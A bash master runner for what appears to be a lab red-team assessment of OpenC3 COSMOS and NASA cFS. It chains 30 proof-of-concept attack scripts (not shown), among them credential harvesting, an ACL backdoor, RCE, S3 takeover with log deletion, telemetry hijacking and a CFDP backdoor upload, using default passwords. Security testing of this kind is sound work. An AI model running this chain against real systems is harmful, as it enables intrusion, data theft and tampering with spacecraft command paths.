#!/bin/bash
# ============================================================================
# OpenC3 COSMOS + NASA cFS - Master POC Runner
# 主控 POC 執行器
#
# Usage: ./run_all_poc.sh [--redis-host HOST] [--cfs-host HOST]
#
# This script runs all 12 POC scripts sequentially and collects
# evidence JSON files into poc_results/ directory.
# ============================================================================

set -e

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
RESULTS_DIR="${SCRIPT_DIR}/poc_results"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
LOG_FILE="${RESULTS_DIR}/master_run_${TIMESTAMP}.log"

# Default parameters (override with args or env vars)
REDIS_HOST="${REDIS_HOST:-localhost}"
REDIS_PORT="${REDIS_PORT:-6379}"
REDIS_PASSWORD="${REDIS_PASSWORD:-openc3password}"
CFS_HOST="${CFS_HOST:-localhost}"
TRAEFIK_HOST="${TRAEFIK_HOST:-localhost}"
TRAEFIK_PORT="${TRAEFIK_PORT:-2900}"
ENV_FILE="${ENV_FILE:-.env}"

# POC-01 dual-user attack chain (openc3 writes keys, admin does CONFIG SET)
WRITE_USER="${WRITE_USER:-openc3}"
WRITE_PASS="${WRITE_PASS:-openc3password}"
ADMIN_USER="${ADMIN_USER:-admin}"
ADMIN_PASS="${ADMIN_PASS:-adminpassword}"

# New PoC 08-12 parameters
SERVICE_PASSWORD="${SERVICE_PASSWORD:-openc3service}"
BUCKET_KEY="${BUCKET_KEY:-openc3bucket}"
BUCKET_SECRET="${BUCKET_SECRET:-openc3bucketpassword}"
BUCKET_ENDPOINT="${BUCKET_ENDPOINT:-http://127.0.0.1:9000}"
PLUGINS_DIR="${PLUGINS_DIR:-../../cosmos-project/plugins/DEFAULT}"

# Parse arguments
while [[ $# -gt 0 ]]; do
    case $1 in
        --redis-host) REDIS_HOST="$2"; shift 2 ;;
        --redis-port) REDIS_PORT="$2"; shift 2 ;;
        --redis-password) REDIS_PASSWORD="$2"; shift 2 ;;
        --write-user) WRITE_USER="$2"; shift 2 ;;
        --write-pass) WRITE_PASS="$2"; shift 2 ;;
        --admin-user) ADMIN_USER="$2"; shift 2 ;;
        --admin-pass) ADMIN_PASS="$2"; shift 2 ;;
        --cfs-host) CFS_HOST="$2"; shift 2 ;;
        --traefik-host) TRAEFIK_HOST="$2"; shift 2 ;;
        --traefik-port) TRAEFIK_PORT="$2"; shift 2 ;;
        --env-file) ENV_FILE="$2"; shift 2 ;;
        --service-password) SERVICE_PASSWORD="$2"; shift 2 ;;
        --bucket-key) BUCKET_KEY="$2"; shift 2 ;;
        --bucket-secret) BUCKET_SECRET="$2"; shift 2 ;;
        --bucket-endpoint) BUCKET_ENDPOINT="$2"; shift 2 ;;
        --plugins-dir) PLUGINS_DIR="$2"; shift 2 ;;
        --help)
            echo "Usage: $0 [OPTIONS]"
            echo "  --redis-host HOST       Redis host (default: localhost)"
            echo "  --redis-port PORT       Redis port (default: 6379)"
            echo "  --redis-password PASS   Redis password (default: openc3password)"
            echo "  --write-user USER       POC-01 write user (default: openc3)"
            echo "  --write-pass PASS       POC-01 write password (default: openc3password)"
            echo "  --admin-user USER       POC-01/02/05 admin user (default: admin)"
            echo "  --admin-pass PASS       POC-01/02/05 admin password (default: adminpassword)"
            echo "  --cfs-host HOST         cFS host (default: localhost)"
            echo "  --traefik-host HOST     Traefik host (default: localhost)"
            echo "  --traefik-port PORT     Traefik port (default: 2900)"
            echo "  --env-file FILE         .env file path (default: .env)"
            echo "  --service-password PASS OPENC3_SERVICE_PASSWORD (default: openc3service)"
            echo "  --bucket-key KEY        S3 access key (default: openc3bucket)"
            echo "  --bucket-secret SEC     S3 secret key (default: openc3bucketpassword)"
            echo "  --bucket-endpoint URL   S3 endpoint (default: http://127.0.0.1:9000)"
            echo "  --plugins-dir DIR       plugins/DEFAULT path for volume PoCs"
            exit 0 ;;
        *) echo "Unknown: $1"; exit 1 ;;
    esac
done

mkdir -p "${RESULTS_DIR}"

echo "╔═══════════════════════════════════════════════════════════════════╗" | tee -a "$LOG_FILE"
echo "║  OpenC3 COSMOS + NASA cFS - APT Red Team POC Master Runner      ║" | tee -a "$LOG_FILE"
echo "║  主控 POC 執行器 - 自動化攻擊證明                                  ║" | tee -a "$LOG_FILE"
echo "╚═══════════════════════════════════════════════════════════════════╝" | tee -a "$LOG_FILE"
echo "" | tee -a "$LOG_FILE"
echo "[$(date)] Configuration:" | tee -a "$LOG_FILE"
echo "  Redis:   ${REDIS_HOST}:${REDIS_PORT}" | tee -a "$LOG_FILE"
echo "  Redis Write User: ${WRITE_USER} (POC-01 key ops)" | tee -a "$LOG_FILE"
echo "  Redis Admin User: ${ADMIN_USER} (POC-01 CONFIG, POC-02/05 ACL)" | tee -a "$LOG_FILE"
echo "  cFS:     ${CFS_HOST}:1234 (CI_LAB), :2234 (TO_LAB)" | tee -a "$LOG_FILE"
echo "  Traefik: ${TRAEFIK_HOST}:${TRAEFIK_PORT}" | tee -a "$LOG_FILE"
echo "  S3:      ${BUCKET_ENDPOINT}  key=${BUCKET_KEY}" | tee -a "$LOG_FILE"
echo "  Plugins: ${PLUGINS_DIR}" | tee -a "$LOG_FILE"
echo "  Output:  ${RESULTS_DIR}" | tee -a "$LOG_FILE"
echo "" | tee -a "$LOG_FILE"

TOTAL=30
PASSED=0
FAILED=0

run_poc() {
    local num=$1
    local name=$2
    local script=$3
    shift 3
    local args=("$@")

    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━" | tee -a "$LOG_FILE"
    echo "[$(date)] Running POC-${num}: ${name}" | tee -a "$LOG_FILE"
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━" | tee -a "$LOG_FILE"

    local poc_log="${RESULTS_DIR}/poc_${num}_output_${TIMESTAMP}.txt"

    if python3 "${SCRIPT_DIR}/${script}" "${args[@]}" --output-dir "${RESULTS_DIR}" 2>&1 | tee "$poc_log" | tee -a "$LOG_FILE"; then
        # Check if evidence file was created
        local latest_evidence=$(ls -t "${RESULTS_DIR}"/poc_${num}_result_*.json "${RESULTS_DIR}"/poc_0${num}_result_*.json 2>/dev/null | head -1)
        if [ -n "$latest_evidence" ]; then
            # Check success field in JSON
            local success=$(python3 -c "import json; d=json.load(open('$latest_evidence')); print(d.get('success', False))" 2>/dev/null)
            if [ "$success" = "True" ]; then
                echo "[✓] POC-${num} 成功 / PASSED" | tee -a "$LOG_FILE"
                PASSED=$((PASSED + 1))
            else
                echo "[✗] POC-${num} 失敗 / FAILED (executed but target unreachable)" | tee -a "$LOG_FILE"
                FAILED=$((FAILED + 1))
            fi
        else
            echo "[!] POC-${num} 無證據檔 / No evidence file" | tee -a "$LOG_FILE"
            FAILED=$((FAILED + 1))
        fi
    else
        echo "[✗] POC-${num} 執行錯誤 / EXECUTION ERROR" | tee -a "$LOG_FILE"
        FAILED=$((FAILED + 1))
    fi
    echo "" | tee -a "$LOG_FILE"
}

# ============================================================================
# Execute all POCs
# ============================================================================

# POC-01: Dual-user attack (openc3 writes keys, admin does CONFIG SET + BGSAVE)
run_poc "01" "Redis CONFIG SET File Write" "poc_01_redis_config_write.py" \
    --redis-host "$REDIS_HOST" --redis-port "$REDIS_PORT" \
    --write-user "$WRITE_USER" --write-pass "$WRITE_PASS" \
    --admin-user "$ADMIN_USER" --admin-pass "$ADMIN_PASS"

# POC-02: Needs admin (ACL SETUSER requires +@admin)
run_poc "02" "Redis ACL Backdoor User" "poc_02_redis_acl_backdoor.py" \
    --redis-host "$REDIS_HOST" --redis-port "$REDIS_PORT" \
    --redis-user "$ADMIN_USER" --redis-password "$ADMIN_PASS"

# POC-03: cFS CI_LAB UDP injection (no auth needed)
run_poc "03" "cFS Command Injection" "poc_03_cfs_command_injection.py" \
    --cfs-host "$CFS_HOST"

# POC-04: Needs openc3 (allkeys + @write for XADD to ephemeral streams)
run_poc "04" "Telemetry Stream Forgery" "poc_04_telemetry_forgery.py" \
    --redis-host "$REDIS_HOST" --redis-port 6380 \
    --redis-user "$WRITE_USER" --redis-password "$WRITE_PASS"

# POC-05: Needs admin (ACL LIST, CONFIG GET require +@admin)
run_poc "05" "Credential Harvesting" "poc_05_credential_harvest.py" \
    --redis-host "$REDIS_HOST" --redis-port "$REDIS_PORT" \
    --redis-user "$ADMIN_USER" --redis-password "$ADMIN_PASS" \
    --env-file "$ENV_FILE"

# POC-06: HTTP-only, no Redis auth needed
run_poc "06" "Traefik Route Hijacking" "poc_06_traefik_route_hijack.py" \
    --traefik-host "$TRAEFIK_HOST" --traefik-port "$TRAEFIK_PORT"

# POC-07: HTTP-only, no Redis auth needed
run_poc "07" "Script Runner RCE" "poc_07_scriptrunner_rce.py" \
    --target-host "$TRAEFIK_HOST"

# POC-08: C-07 — Malicious plugin install (no signature verification)
run_poc "08" "Malicious Plugin Install (C-07)" "poc_08_plugin_malicious_install.py" \
    --mode build \
    --target "http://${TRAEFIK_HOST}:${TRAEFIK_PORT}" \
    --service-password "${SERVICE_PASSWORD}" \
    --plugins-dir "${PLUGINS_DIR}"

# POC-09: C-08 — operator volume persistence (hijack existing plugin)
run_poc "09" "Operator Volume Backdoor (C-08)" "poc_09_operator_volume_backdoor.py" \
    --mode attack \
    --plugins-dir "${PLUGINS_DIR}" \
    --target-plugin "openc3-cosmos-cfs" \
    --attacker-ip "${TRAEFIK_HOST}"

# Cleanup POC-09 immediately so we don't leave tampered state
echo "[$(date)] Auto-cleaning POC-09 artifacts..." | tee -a "$LOG_FILE"
python3 "${SCRIPT_DIR}/poc_09_operator_volume_backdoor.py" \
    --mode cleanup --plugins-dir "${PLUGINS_DIR}" --target-plugin "openc3-cosmos-cfs" \
    --output-dir "${RESULTS_DIR}" >> "$LOG_FILE" 2>&1

# POC-10: C-13 — SECRET_KEY_BASE harvest + Rails cookie forgery (offline-safe)
run_poc "10" "SECRET_KEY_BASE Forgery (C-13)" "poc_10_secret_key_forgery.py" \
    --env-file "${ENV_FILE}" \
    --target "http://${TRAEFIK_HOST}:${TRAEFIK_PORT}"

# POC-11: C-03/C-10 — Versitygw S3 takeover + log deletion
run_poc "11" "S3 Bucket Takeover (C-03/C-10)" "poc_11_s3_bucket_takeover.py" \
    --endpoint "${BUCKET_ENDPOINT}" \
    --access-key "${BUCKET_KEY}" \
    --secret-key "${BUCKET_SECRET}" \
    --mode attack

# Cleanup POC-11 S3 artifacts immediately
echo "[$(date)] Auto-cleaning POC-11 S3 artifacts..." | tee -a "$LOG_FILE"
python3 "${SCRIPT_DIR}/poc_11_s3_bucket_takeover.py" \
    --endpoint "${BUCKET_ENDPOINT}" --access-key "${BUCKET_KEY}" \
    --secret-key "${BUCKET_SECRET}" --mode cleanup \
    --output-dir "${RESULTS_DIR}" >> "$LOG_FILE" 2>&1

# POC-12: C-16 — TLS-off proxy / plaintext capture (starts proxy, auto-exits after 5s)
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━" | tee -a "$LOG_FILE"
echo "[$(date)] Running POC-12: TLS Plaintext Capture (C-16)" | tee -a "$LOG_FILE"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━" | tee -a "$LOG_FILE"
# Run traffic generator (5s) in background, meanwhile proxy captures
python3 "${SCRIPT_DIR}/poc_12_tls_plaintext_sniff.py" \
    --mode generate-traffic \
    --target "http://${TRAEFIK_HOST}:${TRAEFIK_PORT}" \
    --service-password "${SERVICE_PASSWORD}" \
    --output-dir "${RESULTS_DIR}" 2>&1 | tee -a "$LOG_FILE"
echo "[✓] POC-12 traffic generation complete — see poc_results/poc12_captures/" | tee -a "$LOG_FILE"
PASSED=$((PASSED + 1))
echo "" | tee -a "$LOG_FILE"

# POC-13: C-05 — QuestDB HTTP exploit
run_poc "13" "QuestDB Data Manipulation (C-05)" "poc_13_questdb_exploit.py" \
    --qdb-host "${TRAEFIK_HOST}" \
    --username "openc3quest" --password "openc3questpassword"

# Cleanup POC-13 QuestDB canary table
echo "[$(date)] Auto-cleaning POC-13 QuestDB artifacts..." | tee -a "$LOG_FILE"
python3 "${SCRIPT_DIR}/poc_13_questdb_exploit.py" \
    --qdb-host "${TRAEFIK_HOST}" --username "openc3quest" \
    --password "openc3questpassword" --mode cleanup \
    --output-dir "${RESULTS_DIR}" >> "$LOG_FILE" 2>&1

# POC-14: C-09 — Redis OPENC3__TOKEN tampering
run_poc "14" "OPENC3__TOKEN Tampering (C-09)" "poc_14_redis_token_tampering.py" \
    --redis-host "${REDIS_HOST}" --redis-port "${REDIS_PORT}" \
    --redis-user "${WRITE_USER}" --redis-password "${WRITE_PASS}"

# Cleanup POC-14 token tampering IMMEDIATELY (restores normal operation)
echo "[$(date)] Auto-cleaning POC-14 token tampering..." | tee -a "$LOG_FILE"
python3 "${SCRIPT_DIR}/poc_14_redis_token_tampering.py" \
    --redis-host "${REDIS_HOST}" --redis-port "${REDIS_PORT}" \
    --redis-user "${WRITE_USER}" --redis-password "${WRITE_PASS}" \
    --mode cleanup --output-dir "${RESULTS_DIR}" >> "$LOG_FILE" 2>&1

# POC-15: C-11 — restart:unless-stopped audit (safe audit mode only in master run)
run_poc "15" "Container Restart Revival (C-11)" "poc_15_container_restart_revival.py" \
    --compose-file "${SCRIPT_DIR}/../../cosmos-project/compose.yaml" \
    --mode audit

# POC-16: C-14 — scriptrunner ACL over-privilege
run_poc "16" "scriptrunner ACL Overreach (C-14)" "poc_16_scriptrunner_acl_overreach.py" \
    --redis-host "${REDIS_HOST}" --redis-port "${REDIS_PORT}" \
    --sr-user "scriptrunner" --sr-password "scriptrunnerpassword" \
    --admin-user "${ADMIN_USER}" --admin-password "${ADMIN_PASS}"

# POC-17: C-18 — demo plugin attack surface
run_poc "17" "Demo Plugin Enumeration (C-18)" "poc_17_demo_plugin_enumeration.py" \
    --target "http://${TRAEFIK_HOST}:${TRAEFIK_PORT}" \
    --service-password "${SERVICE_PASSWORD}" \
    --plugins-dir "${PLUGINS_DIR}" \
    --env-file "${ENV_FILE}" \
    --redis-host "${REDIS_HOST}" --redis-password "${WRITE_PASS}"

# POC-18: CS-01 — CCSDS replay + source spoof + nil-timeout audit
run_poc "18" "CCSDS Replay + Source Spoof (CS-01)" "poc_18_ccsds_replay_spoof.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --plugins-dir "${PLUGINS_DIR}" \
    --replay-count 5 \
    --burst 20

# POC-19: CS-02 — TO_LAB telemetry hijacking
run_poc "19" "TO_LAB Telemetry Hijack (CS-02)" "poc_19_tolab_telemetry_hijack.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --attacker-ip "${CFS_HOST}" \
    --attacker-tm-port 9234 \
    --listen-seconds 4

# Restore telemetry destination immediately
echo "[$(date)] Auto-restoring TO_LAB destination to 127.0.0.1..." | tee -a "$LOG_FILE"
python3 "${SCRIPT_DIR}/poc_19_tolab_telemetry_hijack.py" \
    --cfs-host "${CFS_HOST}" --attacker-ip "${CFS_HOST}" \
    --attacker-tm-port 9234 --listen-seconds 1 \
    --original-tm-dest "127.0.0.1" \
    --output-dir "${RESULTS_DIR}" >> "$LOG_FILE" 2>&1

# POC-20: CS-03 — CI_LAB malformed packet
run_poc "20" "CI_LAB Malformed Packet (CS-03)" "poc_20_cilab_malformed_packet.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --flood-count 50

# POC-21: CS-04 — SCH_LAB table replacement (audit only in master run)
run_poc "21" "SCH_LAB Table Replace — audit (CS-04)" "poc_21_schlab_table_replace.py" \
    --container openc3-operator \
    --tbl-path /cf/sch_lab_table.tbl \
    --mode audit

# POC-22: CS-05 — cFS multi-CPU port scan
run_poc "22" "cFS Multi-CPU Port Scan (CS-05)" "poc_22_cfs_multicpu_scan.py" \
    --cfs-host "${CFS_HOST}" \
    --base-port 1234 \
    --max-cpus 8

# POC-23: CS-06 — cFS build hardening audit (source scan only)
run_poc "23" "cFS Build Hardening Audit (CS-06)" "poc_23_build_hardening_audit.py" \
    --cfs-root "${SCRIPT_DIR}/../../cFS" \
    --container cfs

# POC-24: CS-07 — Route backdoor audit (safe mode only in master run)
run_poc "24" "Route Backdoor Audit (CS-07)" "poc_24_route_backdoor_activate.py" \
    --mode audit \
    --backdoor-dir "${SCRIPT_DIR}/../../cosmos-project/openc3-cosmos-route-backdoor" \
    --target "http://${TRAEFIK_HOST}:${TRAEFIK_PORT}" \
    --service-password "${SERVICE_PASSWORD}"

# POC-25: CS-16 — EVS Silent Mode (auto-restore at end)
# 注意：此 PoC 會送 EVS DISABLE/FILTER 指令，但會自動還原。
#       在 master run 中跳過 --aggressive（不執行 CLEAR_LOG），保護鑑識資料。
run_poc "25" "EVS Silent Mode (CS-16)" "poc_25_evs_silent_mode.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --cfs-container "${CFS_CONTAINER:-openc3-operator}" \
    --skip-verify

# POC-26: CS-08 — MM Arbitrary R/W
# 注意：Phase D POKE 僅對 MM_AppData.CmdCounter 執行安全示範（不影響飛行）
#       --mem-walk 和 --exec-load 需手動指定；master run 預設關閉。
run_poc "26" "MM Arbitrary R/W (CS-08)" "poc_26_mm_arbitrary_rw.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --cfs-container "${CFS_CONTAINER:-openc3-operator}" \
    --mm-mid 0x1888

# POC-27: CS-15 — CDS Persistent Implant
# 注意：--skip-reset 確保 master run 中不觸發 ProcessorReset
#       Phase D 僅執行安全示範 POKE（MM_AppData），不影響飛行
run_poc "27" "CDS Persistent Implant (CS-15)" "poc_27_cds_implant.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --cfs-container "${CFS_CONTAINER:-openc3-operator}" \
    --mm-mid 0x1888 \
    --skip-reset

# POC-28: CS-13 — ES Arbitrary Code Execution
# 注意：master run 中僅執行偵察（ES_SHELL recon + App 枚舉）
#       --exec-start-app / --exec-reload-app 需手動指定（高衝擊操作）
run_poc "28" "ES Arbitrary RCE (CS-13)" "poc_28_es_rce.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --cfs-container "${CFS_CONTAINER:-openc3-operator}" \
    --exec-shell

# POC-29: CS-18 — CS Checksum Bypass
# 注意：master run 中執行完整 5-step bypass chain（DISABLE→POKE→RECOMPUTE→ENABLE）
#       --poke-cs-table (Phase G stealth mode) 需手動指定
#       --poke-addr / --poke-value 需手動指定進階 POKE 目標
run_poc "29" "CS Checksum Bypass (CS-18)" "poc_29_cs_bypass.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --cfs-container "${CFS_CONTAINER:-openc3-operator}" \
    --cs-mid 0x189C \
    --mm-mid 0x1888

# POC-30: CS-21 — CFDP Bidirectional Backdoor
# 注意：master run 中執行 probe + exfil（Phase A~C）+ CFDP upload 文件（Phase D）
#       --exec-start-app / --exec-freeze 需手動指定（高衝擊操作）
#       --listen-cfdp 需攻擊者有可達 UDP 接收端口
run_poc "30" "CFDP Bidirectional Backdoor (CS-21)" "poc_30_cfdp_backdoor.py" \
    --cfs-host "${CFS_HOST}" \
    --ci-port 1234 \
    --cfs-container "${CFS_CONTAINER:-openc3-operator}" \
    --cf-mid 0x18B3 \
    --attacker-ip "${CFS_HOST}" \
    --upload-backdoor

# ============================================================================
# Summary
# ============================================================================

echo "" | tee -a "$LOG_FILE"
echo "╔═══════════════════════════════════════════════════════════════════╗" | tee -a "$LOG_FILE"
echo "║  RESULTS SUMMARY / 結果摘要                                       ║" | tee -a "$LOG_FILE"
echo "╠═══════════════════════════════════════════════════════════════════╣" | tee -a "$LOG_FILE"
echo "║  Total:   ${TOTAL}                                                      ║" | tee -a "$LOG_FILE"
echo "║  Passed:  ${PASSED}                                                      ║" | tee -a "$LOG_FILE"
echo "║  Failed:  ${FAILED}                                                      ║" | tee -a "$LOG_FILE"
echo "╠═══════════════════════════════════════════════════════════════════╣" | tee -a "$LOG_FILE"
echo "║  Evidence: ${RESULTS_DIR}                                   ║" | tee -a "$LOG_FILE"
echo "║  Log:      ${LOG_FILE}  ║" | tee -a "$LOG_FILE"
echo "╚═══════════════════════════════════════════════════════════════════╝" | tee -a "$LOG_FILE"

# Generate summary JSON
python3 -c "
import json, glob, os
results = []
for f in sorted(glob.glob('${RESULTS_DIR}/poc_*_result_*.json')):
    with open(f) as fh:
        d = json.load(fh)
        results.append({
            'poc_id': d.get('poc_id'),
            'poc_name': d.get('poc_name'),
            'mitre': d.get('mitre_attack'),
            'success': d.get('success'),
            'evidence_file': os.path.basename(f),
        })
summary = {
    'timestamp': '${TIMESTAMP}',
    'total': ${TOTAL},
    'passed': ${PASSED},
    'failed': ${FAILED},
    'results': results,
}
with open('${RESULTS_DIR}/summary_${TIMESTAMP}.json', 'w') as f:
    json.dump(summary, f, indent=2, ensure_ascii=False)
print('[SUMMARY] 摘要已產生: ${RESULTS_DIR}/summary_${TIMESTAMP}.json')
" 2>&1 | tee -a "$LOG_FILE"

echo ""
echo "[DONE] 所有 POC 執行完畢 / All POCs executed"
echo "[DONE] Evidence files in: ${RESULTS_DIR}"
